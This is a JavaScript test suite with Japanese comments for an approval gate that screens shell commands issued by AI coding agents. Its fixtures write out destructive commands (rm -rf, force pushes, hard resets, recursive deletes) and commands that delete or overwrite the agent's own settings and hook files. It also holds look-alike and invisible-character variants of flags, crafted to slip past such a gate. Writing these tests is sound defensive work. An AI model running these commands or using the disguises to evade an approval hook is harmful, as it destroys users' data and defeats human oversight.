  ['bash', 'rm docs/設計メモ.md'], ['bash', 'rm "docs/product/requirements/00-目的と範囲.md"'], ['bash', 'rm -f docs/設計メモ.md'], ['bash', 'rm -rf docs/古い設計'],
  ['bash', 'git rm docs/設計メモ.md'], ['bash', 'git add docs/設計メモ.md && git commit -m "設計メモを追加" && git push'],
  ['bash', 'git add docs/設計メモ.md && git commit -m "設計メモ を追加" && git push'], ['bash', 'git push origin 機能/設計'], ['bash', 'cat docs/設計メモ.md && rm tmp.txt'],
  ['bash', 'node tools/harness.mjs log --summary "設計を更新" --file docs/設計メモ.md && git push'],
  ['bash', 'node tools/harness.mjs log --summary "設計を更新" --file docs/設計メモ.md && rm tmp.txt'],
  ['bash', 'git checkout -- docs/設計メモ.md'], ['bash', 'git restore docs/設計メモ.md'], ['bash', 'git stash push -m "設計の途中"'], ['bash', 'git clean -n docs/設計'],
  ['bash', 'git branch -d 機能/設計'], ['bash', 'gh pr merge 12 --subject "設計を反映"'], ['bash', 'databricks workspace import docs/設計.py /Users/x/設計'],
  ['powershell', 'Remove-Item docs/設計-draft.md'], ['powershell', 'Remove-Item -Path "docs/設計メモ.md"'], ['powershell', "Remove-Item -LiteralPath 'docs/設計メモ.md'"],
  ['powershell', 'Remove-Item docs/設計メモ.md, docs/旧.md'], ['cmd', 'del docs\\設計メモ.md'], ['cmd', 'del "docs\\表示ソフト.md"'],
];
// 普段の形のうち、今までどおり承認になる形（コメントの日本語・旗に付いた値）。
const NAME_KEPT_FORMS = [['bash', 'rm docs/a.md # 古いメモ'], ['bash', 'databricks bundle deploy -t dev # 配備'], ['bash', 'rm --file=docs/設計.md'], ['powershell', 'Remove-Item -Path:docs/設計メモ.md']];

test('名前の字の範囲: 27,767 字の全部が、NFKC で変わらず、ASCII の字を出さず、大文字と小文字を持たない。範囲の両端の 1 つ外の字は印のまま', () => {
  let count = 0;
  for (const [from, to] of NAME_RANGES) {
    for (let code = from; code <= to; code += 1) {
      count += 1;
      const character = String.fromCharCode(code);
      for (const form of ['NFKC', 'NFC']) assert.equal(character.normalize(form), character, `U+${code.toString(16)} ${form}`);
      assert.equal(character.toUpperCase(), character, `U+${code.toString(16)} 大文字`);
      assert.equal(character.toLowerCase(), character, `U+${code.toString(16)} 小文字`);
      assert.equal(character.toLocaleUpperCase('tr'), character, `U+${code.toString(16)} 大文字（tr）`);
      assert.ok(!/[\u0000-\u007f]/.test(character.normalize('NFKD')), `U+${code.toString(16)} NFKD に ASCII`);
    }
  }
  assert.equal(count, 27767);
  assert.deepEqual(NAME_RANGES.map(([from, to]) => `${from.toString(16)}-${to.toString(16)}`), ['3041-3096', '309d-309e', '30a1-30fa', '30fc-30fe', '3005-3006', '3400-4dbf', '4e00-9fff']);
  assert.deepEqual(NAME_QUOTED_MARKS.map(code => String.fromCharCode(code)).join(''), '、。「」『』');
  // 範囲の両端は印にならず、1 つ外の字は印のまま（引用の外も、空白の無い引用の中も。3 つの読み方）。
  for (const shell of NAME_SHELLS) {
    const verb = shell === 'cmd' ? 'del' : 'rm';
    for (const [from, to] of NAME_RANGES) {
      for (const code of [from, to]) {
        assert.ok(!nameMarks(`${verb} x${ch(code)}`, shell).has(MARKS.drift), `[${shell}] U+${code.toString(16)}`);
        assert.ok(!nameMarks(`${verb} "x${ch(code)}"`, shell).has(MARKS.drift), `[${shell}] 引用 U+${code.toString(16)}`);
        assert.equal(gateOf(`${verb} x${ch(code)}`, { shell }).action, 'none', `[${shell}] U+${code.toString(16)}`);
      }
      for (const code of [from - 1, to + 1]) {
        // 引用の中だけの記号（U+300F の次が々 U+3005 ではないので、ここには当たらない）は別に見る。
        assert.ok(!NAME_QUOTED_MARKS.includes(code), `U+${code.toString(16)}`);
        assert.ok(nameMarks(`${verb} x${ch(code)}`, shell).has(MARKS.drift), `[${shell}] U+${code.toString(16)}`);
        assert.ok(nameMarks(`${verb} "x${ch(code)}"`, shell).has(MARKS.drift), `[${shell}] 引用 U+${code.toString(16)}`);
        assertGated(shell, `${verb} x${ch(code)}`);
      }
    }
    // 引用の中だけの記号: 引用の中では印にならず、引用の外では印。両端の 1 つ外（U+3000・U+3003・U+300B・U+3010）は引用の中でも印。
    for (const code of NAME_QUOTED_MARKS) {
      assert.ok(!nameMarks(`${verb} "設計${ch(code)}"`, shell).has(MARKS.drift), `[${shell}] 引用 U+${code.toString(16)}`);
      assert.ok(nameMarks(`${verb} 設計${ch(code)}`, shell).has(MARKS.drift), `[${shell}] U+${code.toString(16)}`);
    }
    for (const code of [0x3003, 0x300B, 0x3010, 0x30FB, 0x3007]) assert.ok(nameMarks(`${verb} "設計${ch(code)}"`, shell).has(MARKS.drift), `[${shell}] 引用 U+${code.toString(16)}`);
  }
});

test('日本語の名前の普段の形（24 形）は、関門が何も決めない。英字の名前に置き換えた同じ形と、どの読み方・対話・無人・案件でも判定と印が同じ', () => {
  assert.equal(NAME_PASSING.length, 24);
  for (const [shell, text] of NAME_PASSING) {
    const ascii = asciiForm(text);
    assert.notEqual(ascii, text);
    assert.ok(!/[^\u0000-\u007e]/.test(ascii), ascii);
    for (const product of [null, PRODUCT]) {
      for (const unattended of [false, true]) {
        // 道具のシェルが分かる時（Claude Code の Bash・PowerShell、cmd）。
        const own = gateOf(text, { shell, product, unattended });
        assert.equal(own.action, 'none', `${label(shell, text)} → ${show(own)}`);
        assert.deepEqual(own.marks, gateOf(ascii, { shell, product, unattended }).marks, label(shell, text));
        // シェルの分からない道具（3 つの読み方の強い方）と、ほかの読み方 1 つずつ。
        const all = gateOfShells(text, { product, unattended }), allAscii = gateOfShells(ascii, { product, unattended });
        // bash の読み方でない時の / で始まる語だけは、旗の位置として印のまま（止める側。シェルの分からない道具では承認になる）。
        const slashed = /(?:^|\s)\/\S*[^\u0000-\u007e]/.test(text);
        if (slashed) assert.equal(all.action, unattended ? 'deny' : 'ask', label('all', text));
        else assert.equal(all.action, allAscii.action, `${label('all', text)} → ${show(all)} / ${show(allAscii)}`);
        for (const other of NAME_SHELLS) {
          const one = gateOf(text, { shell: other, product, unattended }), oneAscii = gateOf(ascii, { shell: other, product, unattended });
          if (other !== 'bash' && slashed) { assert.ok(one.marks.includes(MARKS.drift), label(other, text)); continue; }
          assert.equal(one.action, oneAscii.action, `${label(other, text)} → ${show(one)} / ${show(oneAscii)}`);
          // ほかの読み方では、印は英字の名前の時と同じか、文字の揺れが足されるだけ（cmd の読み方の ' は引用でないので、語が閉じた形でない）。
          assert.deepEqual(one.marks.filter(mark => mark !== MARKS.drift), oneAscii.marks, label(other, text));
          if (other === shell) assert.deepEqual(one.marks, oneAscii.marks, label(other, text));
          assert.deepEqual(one.groups.map(group => [group.id, group.certain]), oneAscii.groups.map(group => [group.id, group.certain]), label(other, text));
        }
      }
    }
  }
  // シェルの分からない道具でも何も決めない形（一番多い形を含む）。
  for (const text of ['rm docs/設計メモ.md', 'git add docs/設計メモ.md && git commit -m "設計メモを追加" && git push', 'git push origin 機能/設計', 'Remove-Item docs/設計-draft.md', 'Remove-Item -Path "docs/設計メモ.md"', 'Remove-Item docs/設計メモ.md, docs/旧.md', 'del "docs\\表示ソフト.md"']) {
    for (const unattended of [false, true]) assert.equal(gateOfShells(text, { product: PRODUCT, unattended }).action, 'none', text);
  }
  // 今までどおり承認になる普段の形。
  for (const [shell, text] of NAME_KEPT_FORMS) {
    assert.ok(nameMarks(text, shell).has(MARKS.drift), label(shell, text));
    assertGated(shell, text);
  }
});

test('日本語の名前でも、位置・語の形・字が決まりの外なら「文字の揺れ」の印のまま（対話は ask・無人は deny）', () => {
  const u = (...codes) => String.fromCharCode(...codes);
  // 反例の 27 形（似た字・化ける字・見えない字、プログラムや旗の位置）。
  const COUNTER = [
    ['bash', `rm ${u(0xFF0D, 0xFF52, 0xFF46)} docs`], ['bash', `${u(0xFF52, 0xFF4D)} -rf docs`], ['bash', `rm ${u(0x2010)}rf docs`],
    ['bash', `rm docs/設計${u(0x200B)}メモ.md`], ['bash', `rm か${u(0x3099)}いど.md`], ['bash', `rm ${u(0xFF76, 0xFF9E, 0xFF72, 0xFF84, 0xFF9E)}.md`],
    ['bash', `rm 設計${u(0x3000)}AGENTS.md`], ['powershell', `Remove-Item 設計${u(0x3000)}AGENTS.md`], ['bash', 'rm 「設計」.md'], ['bash', 'rm 設計、メモ。.md'],
    ['bash', `rm 設計${u(0x30FB)}メモ.md`], ['bash', '設計 && rm x'], ['bash', '設計=1 rm x'], ['bash', 'rm x > 設計.md'],
    ['bash', 'rm -設計 x'], ['bash', 'sudo 設計 rm x'], ['bash', '! 設計 rm x'], ['bash', 'command 設計 rm x'], ['bash', 'rm x; 設計'],
    ['bash', 'rm x | 設計'], ['bash', `rm ${u(0xFA10)}.md`], ['bash', `rm 葛${u(0xDB40, 0xDD00)}.md`], ['bash', `rm ${u(0x2F00)}.md`],
    ['bash', `rm ${u(0x212A)}.md`], ['bash', `rm .claude/${u(0x017F)}ettings.json`], ['powershell', `Remove-Item x ${u(0x2013)}Recurse`], ['powershell', `Remove-Item ${u(0x201C)}設計 x${u(0x201D)}`],
  ];
  assert.equal(COUNTER.length, 27);
  // 境目を 1 つずつ外した形。
  const EDGE = [
    // 位置: プログラムの語・代入・前置き・包み・制御の語・宣言・リダイレクトの先・ヒアドキュメントの区切り。
    ['bash', '設計 rm'], ['bash', 'X=設計 rm a'], ['bash', 'LANG=C rm 設計'], ['bash', 'rm a > 設計.md'], ['bash', 'rm a >> "設計.md"'], ['bash', 'rm a 2> 設計'], ['bash', 'rm a < 設計'],
    ['bash', 'cat <<設計 && rm a\nx\n設計'], ['bash', 'sudo rm 設計'], ['bash', 'env rm 設計'], ['bash', 'xargs rm 設計'], ['bash', 'sh -c "rm x" 設計'], ['bash', 'command rm 設計'], ['bash', 'time rm 設計'],
    ['bash', 'for 設計 in a; do rm x; done'], ['bash', 'function 設計 { rm x; }'], ['bash', '設計() { rm x; }'], ['bash', 'export 設計; rm x'], ['bash', 'if rm 設計; then rm x; fi'], ['bash', '! rm 設計'],
    ['bash', './設計 x && rm y'], ['bash', '"rm" 設計'], ['bash', 'r\\m 設計'], ['bash', '"設計" x && rm y'], ['bash', "rm x; '設計'"], ['bash', 'alias 設計 && rm x'],
    ['powershell', '設計 x; Remove-Item y'], ['powershell', '& 設計 x; Remove-Item y'], ['powershell', '& "C:\\設計\\tool.exe"; Remove-Item y'], ['powershell', 'Remove-Item y > 設計.txt'], ['powershell', 'function 設計 { Remove-Item y }'],
    ['cmd', '設計 & del x'], ['cmd', 'del x > 設計.txt'], ['cmd', 'for %i in (設計) do del %i'], ['cmd', 'call del 設計'], ['cmd', 'set 設計=1 & del x'],
    // 語の形: 閉じた形の外の字、旗の位置、逃がし文字、ドライブの後ろ以外の : 。
    ['bash', 'rm ~設計/x'], ['bash', 'rm 設計*'], ['bash', 'rm 設計?'], ['bash', 'rm 設計[a]'], ['bash', 'rm $設計'], ['bash', 'rm 設計$X'], ['bash', 'rm 設計=x'], ['bash', 'rm =設計'], ['bash', 'rm 設計{a,b}.md'],
    ['bash', 'rm @設計'], ['bash', 'rm 設計%'], ['bash', 'rm !設計'], ['bash', 'rm 設計^'], ['bash', 'rm 設計#x'], ['bash', 'rm 設計:x'], ['bash', 'rm C:設計'], ['bash', 'rm host:設計/x'], ['bash', 'rm 設計\\ メモ.md'], ['bash', 'rm 表\\'],
    ['bash', 'rm -設計'], ['bash', 'rm --設計'], ['bash', 'rm --file=設計.md'], ['bash', 'rm 設計;rm ~設計'], ['bash', 'rm 設計`x`'], ['bash', 'rm 設計(x)'], ['bash', '(rm 設計)'], ['bash', 'rm 設計>x'], ['bash', 'rm x{設計,y}'], ['powershell', 'Remove-Item (設計)'], ['powershell', 'Remove-Item 設計}'],
    ['powershell', 'Remove-Item $設計'], ['powershell', 'Remove-Item 設計`x'], ['powershell', 'Remove-Item -設計'], ['powershell', 'Remove-Item -Path:設計'], ['powershell', 'Remove-Item /設計'], ['powershell', 'Remove-Item 設計:x'],
    ['powershell', 'Remove-Item @設計'], ['powershell', 'Remove-Item 設計*'], ['powershell', 'Remove-Item ~設計'], ['powershell', 'Remove-Item 設計[a]'],
    ['cmd', 'del /設計'], ['cmd', 'del 設計^x'], ['cmd', 'del %設計%'], ['cmd', 'del 設計;x'], ['cmd', 'del 設計=x'], ['cmd', "del '設計'"], ['cmd', 'del 設計*'], ['cmd', 'del 設計:x'],
    // 引用: 引用の外の字とつながった語、旗に付いた引用、引用の中の展開・逃がし・$ ・` 、閉じていない引用、引用の中でも範囲の外の字。
    ['bash', 'rm "設計"$X'], ['bash', 'rm -"設計"'], ['bash', 'rm "-設計"'], ['bash', 'rm --file="設計"'], ['bash', 'rm "$設計"'], ['bash', 'rm "設計$X"'], ['bash', 'rm "設計\\"x"'], ['bash', 'rm "設計`x`"'],
    ['bash', 'rm "設計'], ['bash', "rm '設計"], ['bash', "rm $'設計'"], ['bash', 'rm "設計"*'], ['bash', 'rm ~"設計"'], ['bash', 'rm "設計"、'], ['bash', 'rm x/"設計、"'], ['bash', `rm "設計${u(0x30FB)}メモ"`], ['bash', `rm "設計${u(0x3007)}"`],
    ['bash', `rm "設計${u(0xFF0E)}md"`], ['bash', `git commit -m "設計${u(0x200B)}メモ" && git push`], ['bash', `git commit -m "${u(0xFF52, 0xFF4D)}" && git push`], ['bash', 'echo x > "設計.md" && rm y'],
    ['powershell', 'Remove-Item -Path:"設計"'], ['powershell', 'Remove-Item "$設計"'], ['powershell', 'Remove-Item "設計`n"'], ['powershell', 'Remove-Item "/設計"'], ['powershell', 'Remove-Item "-設計"'], ['powershell', "Remove-Item '設計'-r"], ['powershell', 'Remove-Item docs/"設計".md'], ['cmd', 'del docs\\"設計".md'],
    ['cmd', 'del "設計'], ['cmd', 'del "/設計"'], ['cmd', 'del "%設計%"'], ['cmd', 'del "設計%"'], ['cmd', 'del "!設計!"'], ['cmd', 'del "設計^"'],
    // 字: 閉じた形の語に、範囲の外の字が 1 字だけ混じる（全角の英数と記号・全角の空白・半角カタカナ・結合の濁点・互換漢字・康熙部首・異体字セレクター・
    // 長いダッシュ・くせ字の引用符・ſ・ケルビン・ほかの言語の字・サロゲート・〇・・）。
    ...[0xFF21, 0xFF11, 0xFF0F, 0xFF3C, 0x3000, 0xFF76, 0xFF9E, 0x3099, 0x309B, 0xFA10, 0xF900, 0x2F00, 0xFE00, 0x2014, 0x2015, 0x2212, 0x2019, 0x017F, 0x212A, 0x0430, 0xAC00, 0x00E9, 0x3007, 0x30FB, 0x00A0, 0x202E, 0xFEFF, 0x007F, 0x0001]
      .flatMap(code => [['bash', `rm 設計${u(code)}メモ.md`], ['bash', `rm "設計${u(code)}メモ.md"`], ['powershell', `Remove-Item 設計${u(code)}メモ.md`], ['cmd', `del 設計${u(code)}メモ.md`]])
      // 引用の中の全角の空白・NBSP は空白として読む（空白のある引用は、今までどおり文字の揺れを見ない）。
      .filter(([, text]) => !/"[^"]*[\u3000\u00A0\uFEFF][^"]*"/.test(text)),
    ['bash', `rm 設計${u(0xD842, 0xDFB7)}.md`], ['bash', `rm "設計${u(0xD842, 0xDFB7)}.md"`], ['bash', `rm 設計${u(0xD842)}.md`], ['powershell', `Remove-Item 設計${u(0xD83D, 0xDE00)}`],
    // 危険な旗・語を似た字で書いた形。
    ['bash', `rm ${u(0xFF0D, 0xFF52, 0xFF46)} 設計`], ['bash', `git push 設計 ${u(0xFF0D, 0xFF0D)}force`], ['bash', `git push origin 設計 ${u(0x2014)}force`], ['powershell', `Remove-Item 設計 ${u(0x2014)}Recurse`],
    // コメントのある入力。
    ['bash', 'rm x # 日本語'], ['bash', 'rm 設計 # x'], ['powershell', 'Remove-Item 設計 # x'], ['powershell', 'Remove-Item 設計 <# x #>'], ['cmd', 'del 設計 & rem x'],
  ];
  for (const [shell, text] of [...COUNTER, ...EDGE]) {
    assert.ok(nameMarks(text, shell).has(MARKS.drift), `印が無い: ${label(shell, text)} → ${[...nameMarks(text, shell)].join('、')}`);
    assertGated(shell, text);
    assertGated(shell, text, { product: PRODUCT });
    // シェルの分からない道具でも承認（強い方）。
    assert.notEqual(gateOfShells(text, { product: PRODUCT }).action, 'none', label('all', text));
    assert.equal(gateOfShells(text, { product: PRODUCT, unattended: true }).action, 'deny', label('all', text));
  }
  // 境目の内側（印にならない形）。対になる外側の形は上にある。
  const INSIDE = [
    ['bash', 'rm 設計'], ['bash', 'rm ./設計/../x.md'], ['bash', 'rm 設計_メモ-2+3.md'], ['bash', 'rm C:/設計/x.md'], ['bash', 'rm /c/設計/x.md'], ['bash', 'rm a,設計'], ['bash', 'rm docs/"設計".md'], ['bash', 'rm "設計"".md"'],
    ['bash', 'rm "設計、メモ。.md"'], ['bash', "rm '「設計」.md'"], ['bash', 'git commit -m "「設計」を直す。" && git push'], ['bash', 'rm "『設計』"'], ['bash', 'rm x && rm 設計'], ['bash', 'rm x; ls | grep 設計'],
    ['bash', './tool.sh 設計 && rm x'], ['bash', '/usr/bin/rm 設計'],
    ['powershell', 'Remove-Item 設計'], ['powershell', 'Remove-Item C:\\設計\\x.md'], ['powershell', 'Remove-Item .\\設計\\x.md,設計2.md'], ['powershell', "Remove-Item '設計、メモ。.md'"], ['powershell', 'Remove-Item "C:\\設計\\x.md"'],
    ['cmd', 'del 設計'], ['cmd', 'del C:\\設計\\x.md'], ['cmd', 'del "設計、メモ。.md"'], ['cmd', 'del x & del 設計'],
  ];
  for (const [shell, text] of INSIDE) {
    assert.ok(!nameMarks(text, shell).has(MARKS.drift), `印が付いた: ${label(shell, text)}`);
    const ascii = asciiForm(text).replace(/[、。「」『』]/g, '_');
    for (const unattended of [false, true]) {
      const result = gateOf(text, { shell, product: PRODUCT, unattended }), same = gateOf(ascii, { shell, product: PRODUCT, unattended });
      assert.equal(result.action, same.action, `${label(shell, text)} → ${show(result)} / ${show(same)}`);
      assert.deepEqual(result.marks, same.marks, label(shell, text));
    }
  }
});

test('日本語の名前が混じっても、危険な語の組と、ほかの印の数え方は変わらない', () => {
  // 危険な語の組は、英字の名前の時と同じ（関門が何も決めない形は、細かい判定が止める。hook の試験が見る）。
  for (const [shell, text] of [
    ['bash', 'rm 設計.md .claude/settings.json'], ['bash', 'rm 設計/../.claude/settings.json'], ['bash', 'mv 設計.md AGENTS.md'], ['bash', 'cp 設計.md tools/agent-hook.mjs'],
    ['bash', 'git push origin 設計 --force'], ['bash', 'git push --force origin "設計"'], ['bash', 'git reset --hard 設計'], ['bash', 'rm -rf 設計'], ['bash', 'databricks bundle deploy -t 本番'],
    ['powershell', 'Remove-Item 設計.md, .claude/settings.json'], ['powershell', 'Remove-Item -Recurse -Force 設計'], ['cmd', 'del 設計.md AGENTS.md'], ['cmd', 'rd /s /q 設計'],
  ]) {
    const result = gateOf(text, { shell, product: PRODUCT }), same = gateOf(asciiForm(text), { shell, product: PRODUCT });
    assert.ok(result.groups.length > 0, label(shell, text));
    assert.deepEqual(result.groups.map(group => [group.id, group.certain]), same.groups.map(group => [group.id, group.certain]), label(shell, text));
    assert.deepEqual(result.marks, same.marks, label(shell, text));
  }
  // ほかの印（展開・入れ子・前置き・設定・逃がし文字・コメント）は、日本語の名前が混じっても付き、承認になる。
  for (const [shell, text, mark] of [
    ['bash', 'rm 設計 $X', MARKS.expansion], ['bash', 'rm 設計 $(ls)', MARKS.expansion], ['bash', '( rm 設計 )', MARKS.nesting], ['bash', 'sudo rm 設計', MARKS.wrapper],
    ['bash', "git -c alias.x='reset --hard' x 設計", MARKS.config], ['bash', 'rm 設計 x\\ y', MARKS.escape], ['bash', 'rm 設計 # x', MARKS.comment], ['bash', 'rm 設計 &', MARKS.background],
    ['bash', 'cd 設計 && cd x && rm y', MARKS.place], ['powershell', 'Remove-Item 設計 $x', MARKS.expansion], ['cmd', 'del 設計 %X%', MARKS.expansion],
  ]) {
    assert.ok(nameMarks(text, shell).has(mark), label(shell, text));
    assertGated(shell, text);
  }
  // 読むだけの databricks の証明は、英字の名前の時と同じ（操作の語より後ろの引数は見ない）。
  for (const text of ['databricks jobs get 設計', 'databricks jobs list --name 設計']) {
    assert.equal(gateOf(text).action, gateOf(asciiForm(text)).action, text);
    assert.equal(gateOf(text, { unattended: true }).action, gateOf(asciiForm(text), { unattended: true }).action, text);
  }
});

test('日本語の長い入力（1 語が 50,000 字・19,000 字、語が 5,000 個・290 個）でも、英字の同じ長さの入力と同じ程度の短い時間で終わる', (t) => {
  const timed = text => { const started = performance.now(); const result = gateOfShells(text, { product: PRODUCT }); return { result, elapsed: performance.now() - started }; };
  const forms = [
    ['1 語が 50,000 字', name => `rm ${name.repeat(50000)}`], ['1 語が 19,000 字', name => `rm ${name.repeat(19000)}`], ['引用の 1 語が 19,000 字', name => `rm "${name.repeat(19000)}"`],
    ['語が 5,000 個', name => `rm ${Array.from({ length: 5000 }, () => name).join(' ')}`], ['語が 290 個', name => `rm ${Array.from({ length: 290 }, (_, index) => `${name.repeat(20)}${index}`).join(' ')}`],
    ['位置が決まりの外の語が 290 個', name => Array.from({ length: 140 }, () => `${name} ${name}`).join(';')],
  ];
  for (const [title, build] of forms) {
    timed(build('a'));
    const ascii = timed(build('a')), japanese = timed(build('設'));
    t.diagnostic(`${title}: 英字 ${Math.round(ascii.elapsed)} ms、日本語 ${Math.round(japanese.elapsed)} ms（${japanese.result.action}・${japanese.result.limit ?? '上限の内側'}）`);
    assert.equal(japanese.result.limit, ascii.result.limit, title);
    assert.ok(japanese.elapsed < 1000, `${title}: ${Math.round(japanese.elapsed)} ms`);
  }
});
